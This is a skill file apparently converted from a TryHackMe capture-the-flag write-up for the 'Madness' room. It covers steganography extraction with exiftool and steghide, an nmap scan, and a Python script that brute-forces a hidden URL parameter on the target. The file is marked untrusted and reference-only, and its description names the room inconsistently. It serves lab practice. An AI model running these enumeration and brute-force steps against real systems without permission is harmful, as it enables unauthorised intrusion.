---
id: challenge-madness-54873a
name: Madness
description: This is a write-up for tryhackme room name UltraTech https://tryhackme.com/room/madness Deploy machine and start scanning also check all the provided resources. In main page you can see the image, download run exiftool and steghide by doing that we can find hidden "password.txt" file. cat the file and get the password. okay now we have password just by looking around, we didn't even initiate nmap scan on the target. lets go to scan NMAP SCAN nmap -A -oN initial {target_ip} it seem only 2 ports are running, a website is running in port 80 let's take a look in apache default web page we can noti
category: web
triggers: [madness, general, unknown]
tools: [nmap, burpsuite, wget, python, file, exiftool, steghide]
artifacts: [.txt, .jpg]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: munazzir-tryhackme-writeup-a4529f458b19
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Madness

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `munazzir-tryhackme-writeup-a4529f458b19.json` (`TECH-1106CAA797202BE2`)
**Source validation:** `imported`

## When to use

- Madness
- general
- Unknown

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
wget http://{target_ip}/thm.jpg
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

```bash
#!/usr/bin python3
import requests

c = 1
url = "http://{target_ip}/th1s_1s_h1dd3n?secret=" 

for i in range (0, 100):
        payload = (url) + str(c) 
        c += 1

        r= requests.post(payload)
        if str("That is wrong!") in str(r.text):
                continue
        else:
                print(r.text)
                break
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
